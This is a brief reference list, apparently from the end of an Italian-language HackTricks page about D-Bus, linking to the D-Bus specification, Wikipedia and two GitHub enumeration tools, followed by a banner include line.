- [4] [D-Bus - Wikipedia](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - «Nmap para D-Bus»](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - Documentazione di D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
